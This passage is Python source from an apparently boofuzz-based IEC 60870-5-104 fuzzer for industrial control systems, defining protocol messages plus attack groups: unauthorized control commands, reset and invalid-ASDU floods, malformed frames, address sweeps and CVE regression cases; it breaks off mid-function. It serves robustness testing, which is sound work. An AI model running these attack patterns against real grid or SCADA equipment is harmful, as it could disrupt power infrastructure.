            "default": False,
            "description": "Enable vendor-specific attack patterns",
            "example": "true",
        },
        # IEC 62351 Authentication Options (IEC 62351-5 for IEC 60870-5 protocols)
        "iec62351_username": {
            "type": str,
            "default": "",
            "description": "IEC 62351 username for authentication fuzzing",
            "example": "admin",
        },
        "iec62351_password": {
            "type": str,
            "default": "",
            "description": "IEC 62351 password/key for authentication fuzzing",
            "example": "password123",
        },
        "enable_auth": {
            "type": bool,
            "default": False,
            "description": "Enable IEC 62351 authentication fuzzing",
        },
    }

    @classmethod
    def get_request_definitions(cls) -> List[RequestInfo]:
        """Get static request definitions for --list-requests

        IEC 104 doesn't have authentication but has state requirements:
        - CONNECTED: After TCP connection but before STARTDT
        - DATA_TRANSFER: After STARTDT_ACT/CON handshake (most ASDUs)

        Note: IEC 104 has no protocol-level authentication, so we use
        CONNECTED state for connection setup and ANY for data transfer
        since STARTDT is handled by the connection class.
        """
        return [
            # Connection establishment (before STARTDT handshake)
            RequestInfo(
                "IEC104_Baseline",
                "TESTFR baseline connectivity test",
                "baseline",
                requires_state=CommonState.CONNECTED,
            ),
            RequestInfo(
                "IEC104_Connection",
                "U-format connection establishment",
                "core",
                requires_state=CommonState.CONNECTED,
            ),
            RequestInfo(
                "IEC104_S_Frame",
                "S-format supervisory acknowledgment frames",
                "core",
                requires_state=CommonState.CONNECTED,
            ),
            # Monitoring ASDUs (after STARTDT - data transfer active)
            RequestInfo(
                "IEC104_Monitoring",
                "Single/double point monitoring ASDUs",
                "read",
                requires_state=CommonState.ANY,
            ),  # IEC104Connection handles STARTDT
            RequestInfo(
                "IEC104_Measured_Values",
                "Measured value ASDUs (normalized, scaled, float)",
                "read",
                requires_state=CommonState.ANY,
            ),
            RequestInfo(
                "IEC104_Counters",
                "Integrated totals and counter ASDUs",
                "read",
                requires_state=CommonState.ANY,
            ),
            # Control ASDUs (after STARTDT - data transfer active)
            RequestInfo(
                "IEC104_Control",
                "Control commands (single, double, setpoint)",
                "write",
                requires_state=CommonState.ANY,
            ),
            RequestInfo(
                "IEC104_System",
                "System commands (interrogation, clock sync)",
                "write",
                requires_state=CommonState.ANY,
            ),
            # File transfer (after STARTDT)
            RequestInfo(
                "IEC104_File_Transfer",
                "File transfer ASDUs",
                "write",
                requires_state=CommonState.ANY,
            ),
            # Attack patterns (can be sent in any state to test protocol robustness)
            RequestInfo(
                "IEC104_Attack_Patterns",
                "Known attack patterns and malformed ASDUs",
                "attacks",
                requires_state=CommonState.ANY,
            ),
            RequestInfo(
                "IEC104_Vendor_Attacks",
                "Vendor-specific vulnerability patterns",
                "attacks",
                requires_state=CommonState.ANY,
            ),
            RequestInfo(
                "IEC104_Sequence_Attacks",
                "Sequence number manipulation attacks",
                "attacks",
                requires_state=CommonState.ANY,
            ),
            # Real lib60870-C 2.4.0 parser CVEs (CISA ICSA-26-211-11).
            RequestInfo(
                "IEC104_VSQ_Overflow",
                "VSQ object-count exceeds ASDU body OOB read (CVE-2026-63033)",
                "attacks",
                requires_state=CommonState.ANY,
            ),
            RequestInfo(
                "IEC104_TestCommand_Overflow",
                "TypeID 104 (C_TS_NA_1) inflated object-count OOB read (CVE-2026-61893)",
                "attacks",
                requires_state=CommonState.ANY,
            ),
            RequestInfo(
                "IEC104_APDU_Length_Lie",
                "I-format APDU length declares more/less than the real frame length",
                "attacks",
                requires_state=CommonState.ANY,
            ),
            # IEC 62351 Authentication fuzzing
            RequestInfo(
                "IEC104_IEC62351_Auth",
                "IEC 62351-5 authentication service fuzzing",
                "auth",
                requires_state=CommonState.ANY,
            ),
        ]

    def __init__(self, config: FuzzerConfig, connection_factory=None):
        """Initialize IEC 104 fuzzer with StateContext integration.

        State Machine V2 Integration:
        This constructor demonstrates the recommended pattern for integrating
        StateContext into protocol fuzzers:

        1. Create StateContext BEFORE super().__init__ if needed in _define_protocol
        2. Initialize state machine with the context
        3. Access sequences via state_machine.context.get_sequence_manager()

        The StateContext persists across:
        - State transitions within a connection
        - Multiple fuzz iterations (unless explicitly reset)
        - Parent/child context hierarchy (for nested protocols)
        """
        config.protocol_type = ProtocolType.IEC104  # Use IEC104 connection with auto STARTDT

        # State Machine V2: Create shared StateContext for protocol
        # This context carries data between state transitions and across requests
        self._state_context = StateContext()

        # Initialize the IEC 104 state machine with shared context
        # The state machine configures sequence numbers in the context
        self._iec104_state_machine = IEC104StateMachine(context=self._state_context)

        # Call parent init (this calls _define_protocol)
        super().__init__(config, connection_factory)

        # For backward compatibility, also expose as state_machine property
        self.state_machine = self._iec104_state_machine

        # Transition the state machine to DATA_TRANSFER. The IEC104SocketConnection
        # performs the STARTDT_ACT / STARTDT_CON handshake before any boofuzz Request
        # is sent - so by the time the fuzzer runs its sequence, the protocol is
        # already in DATA_TRANSFER. Without this transition, every Request tagged
        # ``requires_state="DATA_TRANSFER"`` would be incorrectly blocked.
        # (Audit finding B8, fixed 1.0.)
        try:
            self._iec104_state_machine.start_data_transfer()
        except Exception as exc:
            self.log.debug(f"[IEC104] Could not pre-transition to DATA_TRANSFER: {exc}")

        # Log context initialization
        self.log.debug(f"[IEC104] StateContext initialized: {self._state_context}")
        self.log.debug(
            f"[IEC104] Sequences configured: {self._state_context.get_sequence_manager('iec104').to_dict()}"
        )

    @property
    def context(self) -> StateContext:
        """Get the StateContext for data propagation.

        Protocols can use this to access shared state:
            ctx = fuzzer.context
            send_seq = ctx.get_sequence_manager("iec104").get("send_seq")
            last_response = ctx.get_response("INTERROGATION")
        """
        return self._state_context

    @property
    def send_seq(self) -> int:
        """Get current send sequence number (backward compatible property).

        Deprecated: Use state_machine.get_send_sequence() instead.
        """
        return self._iec104_state_machine.get_send_sequence()

    @property
    def recv_seq(self) -> int:
        """Get current receive sequence number (backward compatible property).

        Deprecated: Use state_machine.get_recv_sequence() instead.
        """
        return self._iec104_state_machine.get_recv_sequence()

    def _create_authenticator(self, config: FuzzerConfig) -> Optional[ProtocolAuthenticator]:
        """IEC 104 doesn't require authentication - return None."""
        return None

    def setup_custom_monitors(self):
        """
        Setup IEC 104-specific monitoring with TESTFR frame validation.

        Uses protocol-specific IEC104Monitor that sends TESTFR (Test Frame)
        U-format frames and validates TESTFR ACK responses. This provides
        protocol-level health checking beyond basic TCP socket connectivity.

        Returns:
            List of monitor instances for IEC 104 service health checking
        """
        from oida.fuzz.monitors import IEC104Monitor

        # Create IEC 104 TESTFR monitor
        # Lower failure_threshold to detect crashes faster
        iec104_monitor = IEC104Monitor(
            host=self.config.target_ip,
            port=self.config.target_port or 2404,
            timeout=2,
            check_interval=3,  # Check every 3 test cases (CombinedMonitor overrides)
            failure_threshold=1,  # Trigger recovery after just 1 failed check
        )

        return [iec104_monitor]

    def _define_protocol(self):
        """Define IEC 104 protocol using Block hierarchy"""

        global _default_ca
        _default_ca = int(self.config.get_option("common_address", 1)) & 0xFFFF
        try:
            self._define_requests()
        finally:
            _default_ca = 1

    def _define_requests(self):
        # Connection establishment
        self._create_connection_sequence()

        # Core ASDU testing
        self._add_core_asdus()

        # Attack patterns
        self._add_attack_patterns()

        # Real lib60870-C parser CVE regression requests (always advertised;
        # gated per-group so --enable/--disable can target each individually).
        self._add_cve_regression_requests()

        # File transfer / vendor / auth groups are opt-in via config flags, but an
        # explicit `--enable <group>` whitelist must also pull them in (otherwise the
        # advertised group can never be fuzzed in isolation). is_request_enabled() is
        # not enough: it returns True for everything on a default run, which would turn
        # these opt-in groups on by default - so check explicit whitelist membership.
        def _explicitly_enabled(group: str) -> bool:
            return self._enabled_requests is not None and group in self._enabled_requests

        # File transfer patterns
        if self.config.get_option("enable_file_transfer", False) or _explicitly_enabled(
            "IEC104_File_Transfer"
        ):
            self._add_file_transfer_patterns()

        # Optional advanced features
        if self.config.get_option("enable_vendor_attacks", False) or _explicitly_enabled(
            "IEC104_Vendor_Attacks"
        ):
            self._add_vendor_patterns()

        # IEC 62351 Authentication fuzzing
        if self.config.get_option("enable_auth", False) or _explicitly_enabled(
            "IEC104_IEC62351_Auth"
        ):
            self._add_iec62351_auth_patterns()

    def _create_connection_sequence(self):
        """Create connection establishment sequence.

        Note: The STARTDT handshake is performed in IEC104SocketConnection.open().
        These requests are for testing U-format frame fuzzing after connection is established.

        Requests are gated by the advertised request groups (see
        get_request_definitions): the TESTFR baseline maps to IEC104_Baseline,
        U-format frames to IEC104_Connection, and S-format frames to
        IEC104_S_Frame so --enable/--disable on those names takes effect.
        """
        baseline_enabled = self.is_request_enabled("IEC104_Baseline")
        connection_enabled = self.is_request_enabled("IEC104_Connection")
        s_frame_enabled = self.is_request_enabled("IEC104_S_Frame")

        # STARTDT activation - non-fuzzable baseline test
        if connection_enabled:
            startdt_baseline = create_apci_u_format(
                "STARTDT_ACT", UFormat_Functions.STARTDT_ACT, fuzzable=False
            )
            self.session.connect(Request("STARTDT_Baseline", children=(startdt_baseline,)))

        # TESTFR activation - non-fuzzable baseline test (IEC104_Baseline)
        if baseline_enabled:
            testfr_baseline = create_apci_u_format(
                "TESTFR_ACT", UFormat_Functions.TESTFR_ACT, fuzzable=False
            )
            self.session.connect(Request("TESTFR_Baseline", children=(testfr_baseline,)))

        if connection_enabled:
            # Fuzzable U-format frames for attack testing
            startdt_fuzz = create_apci_u_format(
                "STARTDT_ACT_Fuzz", UFormat_Functions.STARTDT_ACT, fuzzable=True
            )
            self.session.connect(Request("STARTDT_Fuzz", children=(startdt_fuzz,)))

            testfr_fuzz = create_apci_u_format(
                "TESTFR_ACT_Fuzz", UFormat_Functions.TESTFR_ACT, fuzzable=True
            )
            self.session.connect(Request("TESTFR_Fuzz", children=(testfr_fuzz,)))

            # STOPDT activation
            stopdt = create_apci_u_format("STOPDT_ACT", UFormat_Functions.STOPDT_ACT, fuzzable=True)
            self.session.connect(Request("STOPDT", children=(stopdt,)))

        # S-format (supervisory) frames for acknowledgment fuzzing
        if s_frame_enabled:
            s_frame_baseline = create_apci_s_format("S_Frame_Baseline", recv_seq=0, fuzzable=False)
            self.session.connect(Request("S_Frame_Baseline", children=(s_frame_baseline,)))

            s_frame_fuzz = create_apci_s_format("S_Frame_Fuzz", recv_seq=0, fuzzable=True)
            self.session.connect(Request("S_Frame_Fuzz", children=(s_frame_fuzz,)))

    def _add_core_asdus(self):
        """Add core essential ASDU types - monitoring messages.

        Each ASDU is gated by the advertised request group it belongs to
        (see get_request_definitions) so --enable/--disable on those group
        names actually controls which families are connected:
          - IEC104_Monitoring     : M_SP/M_DP/M_ST/M_BO point info (+ time-tagged)
          - IEC104_Measured_Values: M_ME measured values (+ time-tagged)
          - IEC104_Counters       : M_IT integrated totals (+ time-tagged)
          - IEC104_Control        : C_SC/C_DC/C_RC/C_SE/C_BO commands (+ time-tagged)
          - IEC104_System         : interrogation/clock/test/reset/parameter cmds
        """
        monitoring = self.is_request_enabled("IEC104_Monitoring")
        measured = self.is_request_enabled("IEC104_Measured_Values")
        counters = self.is_request_enabled("IEC104_Counters")
        control = self.is_request_enabled("IEC104_Control")
        system = self.is_request_enabled("IEC104_System")

        if monitoring:
            self._add_monitoring_asdus()
        if measured:
            self._add_measured_value_asdus()
        if counters:
            self._add_counter_asdus()
        if monitoring or measured or counters:
            self._add_time_tagged_monitoring_asdus(monitoring, measured, counters)
        if control:
            self._add_control_asdus()
        if system:
            self._add_system_asdus()

    def _add_monitoring_asdus(self):
        """Single/double/step/bitstring point monitoring ASDUs (IEC104_Monitoring)."""
        # Single-point information
        self.session.connect(
            create_complete_asdu_message(
                "M_SP_NA_1",
                ASDU_Types.M_SP_NA_1,
                create_info_object_single_point(0x000001, 0x01),
            )
        )

        # Double-point information
        self.session.connect(
            create_complete_asdu_message(
                "M_DP_NA_1",
                ASDU_Types.M_DP_NA_1,
                create_info_object_double_point(0x000002, 0x02),
            )
        )

        # Step position information
        self.session.connect(
            create_complete_asdu_message(
                "M_ST_NA_1",
                ASDU_Types.M_ST_NA_1,
                create_info_object_step_position(0x000003, 0x7F, 0x00),
            )
        )

        # Bitstring of 32 bit
        self.session.connect(
            create_complete_asdu_message(
                "M_BO_NA_1",
                ASDU_Types.M_BO_NA_1,
                create_info_object_bitstring(0x000004, 0x12345678, 0x00),
            )
        )

    def _add_measured_value_asdus(self):
        """Measured value ASDUs - normalized/scaled/float (IEC104_Measured_Values)."""
        # Measured value normalized
        self.session.connect(
            create_complete_asdu_message(
                "M_ME_NA_1",
                ASDU_Types.M_ME_NA_1,
                create_info_object_measured_normalized(0x000005, 16384, 0x00),
            )
        )

        # Measured value scaled
        self.session.connect(
            create_complete_asdu_message(
                "M_ME_NB_1",
                ASDU_Types.M_ME_NB_1,
                create_info_object_measured_scaled(0x000006, 1000, 0x00),
            )
        )

        # Measured value floating point
        self.session.connect(
            create_complete_asdu_message(
                "M_ME_NC_1",
                ASDU_Types.M_ME_NC_1,
                create_info_object_measured_float(0x000007, 123.45, 0xC0),
            )
        )

    def _add_counter_asdus(self):
        """Integrated totals / counter ASDUs (IEC104_Counters)."""
        # Integrated totals
        self.session.connect(
            create_complete_asdu_message(
                "M_IT_NA_1",
                ASDU_Types.M_IT_NA_1,
                create_info_object_integrated_totals(0x000008, 12345),
            )
        )

    def _add_time_tagged_monitoring_asdus(self, monitoring, measured, counters):
        """Time-tagged monitoring/measured/counter ASDUs, each gated by its group."""
        if monitoring:
            self._add_time_tagged_point_asdus()
        if measured:
            self._add_time_tagged_measured_asdus()
        if counters:
            self._add_time_tagged_counter_asdus()

    def _add_time_tagged_point_asdus(self):
        """Time-tagged point monitoring ASDUs (IEC104_Monitoring)."""
        # Time-tagged single-point
        self.session.connect(
            create_complete_asdu_message(
                "M_SP_TB_1",
                ASDU_Types.M_SP_TB_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_single_point(0x000001, 0x01),
                        create_cp56time2a("time_tag"),
                    ),
                ),
            )
        )

        # Time-tagged double-point
        self.session.connect(
            create_complete_asdu_message(
                "M_DP_TB_1",
                ASDU_Types.M_DP_TB_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_double_point(0x000002, 0x02),
                        create_cp56time2a("time_tag"),
                    ),
                ),
            )
        )

        # Time-tagged step position
        self.session.connect(
            create_complete_asdu_message(
                "M_ST_TB_1",
                ASDU_Types.M_ST_TB_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_step_position(0x000003, 0x7F, 0x00),
                        create_cp56time2a("time_tag"),
                    ),
                ),
            )
        )

        # Time-tagged bitstring
        self.session.connect(
            create_complete_asdu_message(
                "M_BO_TB_1",
                ASDU_Types.M_BO_TB_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_bitstring(0x000004, 0x12345678, 0x00),
                        create_cp56time2a("time_tag"),
                    ),
                ),
            )
        )

    def _add_time_tagged_measured_asdus(self):
        """Time-tagged measured value ASDUs (IEC104_Measured_Values)."""
        # Time-tagged measured value normalized
        self.session.connect(
            create_complete_asdu_message(
                "M_ME_TD_1",
                ASDU_Types.M_ME_TD_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_measured_normalized(0x000005, 16384, 0x00),
                        create_cp56time2a("time_tag"),
                    ),
                ),
            )
        )

        # Time-tagged measured value scaled
        self.session.connect(
            create_complete_asdu_message(
                "M_ME_TE_1",
                ASDU_Types.M_ME_TE_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_measured_scaled(0x000006, 1000, 0x00),
                        create_cp56time2a("time_tag"),
                    ),
                ),
            )
        )

        # Time-tagged measured value floating point
        self.session.connect(
            create_complete_asdu_message(
                "M_ME_TF_1",
                ASDU_Types.M_ME_TF_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_measured_float(0x000007, 123.45, 0x00),
                        create_cp56time2a("time_tag"),
                    ),
                ),
            )
        )

    def _add_time_tagged_counter_asdus(self):
        """Time-tagged integrated totals (IEC104_Counters)."""
        # Time-tagged integrated totals
        self.session.connect(
            create_complete_asdu_message(
                "M_IT_TB_1",
                ASDU_Types.M_IT_TB_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_integrated_totals(0x000008, 12345),
                        create_cp56time2a("time_tag"),
                    ),
                ),
            )
        )

    def _add_control_asdus(self):
        """Control command ASDUs - single/double/step/setpoint/bitstring (IEC104_Control)."""
        # Control commands
        # Single command
        self.session.connect(
            create_complete_asdu_message(
                "C_SC_NA_1",
                ASDU_Types.C_SC_NA_1,
                create_info_object_single_command(0x001001, 0x81),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Double command
        self.session.connect(
            create_complete_asdu_message(
                "C_DC_NA_1",
                ASDU_Types.C_DC_NA_1,
                create_info_object_double_command(0x001002, 0x02),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Regulating step command
        self.session.connect(
            create_complete_asdu_message(
                "C_RC_NA_1",
                ASDU_Types.C_RC_NA_1,
                create_info_object_regulating_step(0x001003, 0x01),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Set-point command normalized
        self.session.connect(
            create_complete_asdu_message(
                "C_SE_NA_1",
                ASDU_Types.C_SE_NA_1,
                create_info_object_setpoint_normalized(0x002001, 16384, 0x00, 0x81),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Set-point command scaled
        self.session.connect(
            create_complete_asdu_message(
                "C_SE_NB_1",
                ASDU_Types.C_SE_NB_1,
                create_info_object_setpoint_scaled(0x002002, 1000, 0x00, 0x81),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Set-point command floating point
        self.session.connect(
            create_complete_asdu_message(
                "C_SE_NC_1",
                ASDU_Types.C_SE_NC_1,
                create_info_object_setpoint_float(0x002003, 100.0, 0x00, 0x81),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Bitstring command
        self.session.connect(
            create_complete_asdu_message(
                "C_BO_NA_1",
                ASDU_Types.C_BO_NA_1,
                create_info_object_bitstring_command(0x003001, 0x12345678, 0x81),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Time-tagged control commands
        self.session.connect(
            create_complete_asdu_message(
                "C_SC_TA_1",
                ASDU_Types.C_SC_TA_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_single_command(0x001001, 0x81),
                        create_cp56time2a("time_tag"),
                    ),
                ),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        self.session.connect(
            create_complete_asdu_message(
                "C_DC_TA_1",
                ASDU_Types.C_DC_TA_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_double_command(0x001002, 0x02),
                        create_cp56time2a("time_tag"),
                    ),
                ),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        self.session.connect(
            create_complete_asdu_message(
                "C_RC_TA_1",
                ASDU_Types.C_RC_TA_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_regulating_step(0x001003, 0x01),
                        create_cp56time2a("time_tag"),
                    ),
                ),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        self.session.connect(
            create_complete_asdu_message(
                "C_SE_TA_1",
                ASDU_Types.C_SE_TA_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_setpoint_normalized(0x002001, 16384, 0x00, 0x81),
                        create_cp56time2a("time_tag"),
                    ),
                ),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        self.session.connect(
            create_complete_asdu_message(
                "C_SE_TB_1",
                ASDU_Types.C_SE_TB_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_setpoint_scaled(0x002002, 1000, 0x00, 0x81),
                        create_cp56time2a("time_tag"),
                    ),
                ),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        self.session.connect(
            create_complete_asdu_message(
                "C_SE_TC_1",
                ASDU_Types.C_SE_TC_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_setpoint_float(0x002003, 100.0, 0x00, 0x81),
                        create_cp56time2a("time_tag"),
                    ),
                ),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        self.session.connect(
            create_complete_asdu_message(
                "C_BO_TA_1",
                ASDU_Types.C_BO_TA_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_bitstring_command(0x003001, 0x12345678, 0x81),
                        create_cp56time2a("time_tag"),
                    ),
                ),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

    def _add_system_asdus(self):
        """System / interrogation / clock / parameter command ASDUs (IEC104_System)."""
        # System commands
        # General interrogation
        self.session.connect(
            create_complete_asdu_message(
                "C_IC_NA_1",
                ASDU_Types.C_IC_NA_1,
                create_info_object_interrogation(0x000000, 0x14),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Counter interrogation
        self.session.connect(
            create_complete_asdu_message(
                "C_CI_NA_1",
                ASDU_Types.C_CI_NA_1,
                create_info_object_interrogation(0x000000, 0x05),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Read command
        self.session.connect(
            create_complete_asdu_message(
                "C_RD_NA_1",
                ASDU_Types.C_RD_NA_1,
                create_info_object_read_command(0x000001),
                cot=CauseOfTransmission.REQUEST,
            )
        )

        # Clock synchronization
        self.session.connect(
            create_complete_asdu_message(
                "C_CS_NA_1",
                ASDU_Types.C_CS_NA_1,
                create_info_object_clock_sync(0x000000),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Test command
        self.session.connect(
            create_complete_asdu_message(
                "C_TS_NA_1",
                ASDU_Types.C_TS_NA_1,
                create_info_object_test_command(0x000000, 0xAAAA),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Reset process command
        self.session.connect(
            create_complete_asdu_message(
                "C_RP_NA_1",
                ASDU_Types.C_RP_NA_1,
                create_info_object_interrogation(0x000000, 0x01),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Delay acquisition command
        self.session.connect(
            create_complete_asdu_message(
                "C_CD_NA_1",
                ASDU_Types.C_CD_NA_1,
                Block(
                    "info_object",
                    children=(
                        Bytes(
                            "ioa",
                            (0x000000).to_bytes(3, "little"),
                            size=3,
                            fuzzable=True,
                        ),
                        Word("delay", 1000, endian="<", fuzzable=True),
                    ),
                ),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Test command with time tag
        self.session.connect(
            create_complete_asdu_message(
                "C_TS_TA_1",
                ASDU_Types.C_TS_TA_1,
                Block(
                    "info_with_time",
                    children=(
                        create_info_object_test_command(0x000000, 0xAAAA),
                        create_cp56time2a("time_tag"),
                    ),
                ),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # End of initialization
        self.session.connect(
            create_complete_asdu_message(
                "M_EI_NA_1",
                ASDU_Types.M_EI_NA_1,
                create_info_object_interrogation(0x000000, 0x01),
            )
        )

        # Parameter commands
        # Parameter of measured values, normalized
        self.session.connect(
            create_complete_asdu_message(
                "P_ME_NA_1",
                ASDU_Types.P_ME_NA_1,
                create_info_object_parameter(0x004001, 16384, 0x00, 0x01, 0x01),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Parameter of measured values, scaled
        self.session.connect(
            create_complete_asdu_message(
                "P_ME_NB_1",
                ASDU_Types.P_ME_NB_1,
                create_info_object_parameter(0x004002, 1000, 0x00, 0x01, 0x01),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Parameter of measured values, floating point
        self.session.connect(
            create_complete_asdu_message(
                "P_ME_NC_1",
                ASDU_Types.P_ME_NC_1,
                Block(
                    "info_object",
                    children=(
                        Bytes(
                            "ioa",
                            (0x004003).to_bytes(3, "little"),
                            size=3,
                            fuzzable=True,
                        ),
                        DWord(
                            "value",
                            int.from_bytes(struct.pack("<f", 100.0), "little"),
                            endian="<",
                            fuzzable=True,
                        ),
                        # QPM is a single octet (KPA + LPC + POP), not three.
                        Byte("qpm", (0x01 & 0x3F) | (0x01 << 6), fuzzable=True),
                    ),
                ),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Parameter activation
        self.session.connect(
            create_complete_asdu_message(
                "P_AC_NA_1",
                ASDU_Types.P_AC_NA_1,
                create_info_object_interrogation(0x000000, 0x01),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

    def _add_attack_patterns(self):
        """Add consolidated attack patterns based on research.

        Gated by the advertised IEC104_Attack_Patterns group, except the
        sequence-number manipulation request which belongs to the separate
        IEC104_Sequence_Attacks group so each advertised name controls
        something (see get_request_definitions).
        """
        attack_enabled = self.is_request_enabled("IEC104_Attack_Patterns")
        sequence_enabled = self.is_request_enabled("IEC104_Sequence_Attacks")

        if not (attack_enabled or sequence_enabled):
            return

        intensity = self.config.get_option("attack_intensity", "medium")

        if attack_enabled:
            self._add_attack_pattern_requests(intensity)

        if sequence_enabled:
            self._add_sequence_attack_requests()

    def _add_attack_pattern_requests(self, intensity):
        """Malformed/DoS/reconnaissance attack requests (IEC104_Attack_Patterns)."""
        # Reconnaissance - Device discovery
        self.session.connect(
            create_complete_asdu_message(
                "ATTACK_DeviceDiscovery",
                ASDU_Types.C_IC_NA_1,
                create_info_object_interrogation(0x000000, 0x14),
            )
        )

        # Reconnaissance - Address enumeration (multiple addresses)
        for i in range(5):
            self.session.connect(
                create_complete_asdu_message(
                    f"ATTACK_AddrEnum_{i}",
                    ASDU_Types.M_SP_NA_1,
                    create_info_object_single_point(0x000001 + i, 0x01),
                )
            )

        # Operation failure - Invalid measurement (infinity)
        self.session.connect(
            create_complete_asdu_message(
                "ATTACK_InvalidMeasurement",
                ASDU_Types.M_ME_NC_1,
                create_info_object_measured_float(0x000001, float("inf"), 0xFF),
            )
        )

        # Operation failure - Unauthorized command
        self.session.connect(
            create_complete_asdu_message(
                "ATTACK_UnauthorizedCommand",
                ASDU_Types.C_SC_NA_1,
                create_info_object_single_command(0x001001, 0x81),
                cot=CauseOfTransmission.ACTIVATION,
            )
        )

        # Operation failure - Rapid command sequence
        for i in range(5):
            self.session.connect(
                create_complete_asdu_message(
                    f"ATTACK_RapidCmd_{i}",
                    ASDU_Types.C_SC_NA_1,
                    create_info_object_single_command(0x001001, 0x81 if i % 2 else 0x82),
                    cot=CauseOfTransmission.ACTIVATION,
                )
            )

        # DoS - Reset flood
        flood_count = 10 if intensity == "low" else 20
        for i in range(flood_count):
            startdt = create_apci_u_format(f"ATTACK_ResetFlood_{i}", UFormat_Functions.STARTDT_ACT)
            self.session.connect(Request(f"ATTACK_ResetFlood_{i}", children=(startdt,)))

        # DoS - Invalid ASDU flood
        invalid_count = 5 if intensity == "low" else 15
        for i in range(invalid_count):
            self.session.connect(
                Request(
                    f"ATTACK_InvalidFlood_{i}",
                    children=(
                        create_apci_i_format_header("apci"),
                        Block(
                            "asdu_block",
                            children=(
                                Byte("invalid_type", 255, fuzzable=True),
                                SmartBytes(
                                    "invalid_payload",
                                    b"\xff" * 10,
                                    max_len=250,
                                    fuzzable=True,
                                ),
                            ),
                        ),
                    ),
                )
            )

        # DoS - Malformed APCI
        self.session.connect(
            Request(
                "ATTACK_MalformedAPCI",
                children=(
                    Static("start", b"\x68"),
                    Byte("bad_length", 0xFF, fuzzable=True),
                    Byte("bad_control_1", 0x00, fuzzable=True),
                    Byte("bad_control_2", 0x00, fuzzable=True),
                    SmartBytes("junk_data", b"\x00" * 100, max_len=250, fuzzable=True),
                ),
            )
        )

        # Protocol violation - Wrong COT for ASDU type
        self.session.connect(
            create_complete_asdu_message(
                "ATTACK_WrongCOT",
                ASDU_Types.M_SP_NA_1,
                create_info_object_single_point(0x000001, 0x01),
                cot=CauseOfTransmission.ACTIVATION,  # Wrong COT for monitoring ASDU
            )
        )

        # Protocol violation - Zero-length payload
        self.session.connect(
            Request(
                "ATTACK_ZeroPayload",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            create_asdu_header(
                                ASDU_Types.C_IC_NA_1, CauseOfTransmission.ACTIVATION
                            ),
                            # No information object = zero-length
                        ),
                    ),
                ),
            )
        )

        # Protocol violation - Maximum payload
        self.session.connect(
            Request(
                "ATTACK_MaxPayload",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            create_asdu_header(ASDU_Types.F_SG_NA_1),
                            Block(
                                "info_object",
                                children=(
                                    Bytes(
                                        "ioa",
                                        (0x010000).to_bytes(3, "little"),
                                        size=3,
                                        fuzzable=True,
                                    ),
                                    SmartBytes(
                                        "large_payload",
                                        b"X" * 240,
                                        max_len=240,
                                        fuzzable=True,
                                    ),
                                ),
                            ),
                        ),
                    ),
                ),
            )
        )

        # ASDU TypeId sweep: valid (1-127), reserved (128-135), vendor (136-255).
        # Pair with a Common Address sweep across boundary values (0, 1, 0x7FFF,
        # 0x8000, 0xFFFE, 0xFFFF) to catch parsers that hard-code CA==1 or
        # mis-handle the reserved CA=0/broadcast CA=0xFFFF.
        # Refs: cve_patterns.json#iec104-asdu-type-id-reserved,
        #       cve_patterns.json#iec104-common-address-sweep.
        self.session.connect(
            Request(
                "IEC104_ASDU_TypeId",
                children=(
                    create_apci_i_format_header("apci"),
                    Block(
                        "asdu_block",
                        children=(
                            Group(
                                "ASDU.TypeId",
                                values=[
                                    bytes([n]) for n in list(range(1, 128)) + list(range(128, 256))
                                ],
                            ),
                            Byte("vsq", 0x01, fuzzable=True),
                            Word("cot", CauseOfTransmission.SPONTANEOUS, endian="<", fuzzable=True),
                            Group(
                                "ASDU.CommonAddress",
                                values=[
                                    struct.pack("<H", v) for v in (0, 1, 65534, 65535, 32767, 32768)
                                ],
                            ),
                            create_info_object_single_point(0x000001, 0x01),
                        ),
                    ),
                ),
            )
        )

    def _add_sequence_attack_requests(self):
        """Sequence-number manipulation attacks (IEC104_Sequence_Attacks)."""
        # Protocol violation - Invalid sequence numbers
        self.session.connect(
            Request(
                "ATTACK_InvalidSeqNum",
                children=(
                    Static("start", b"\x68"),
                    Size(
                        "length",
                        block_name="asdu_block",
                        length=1,
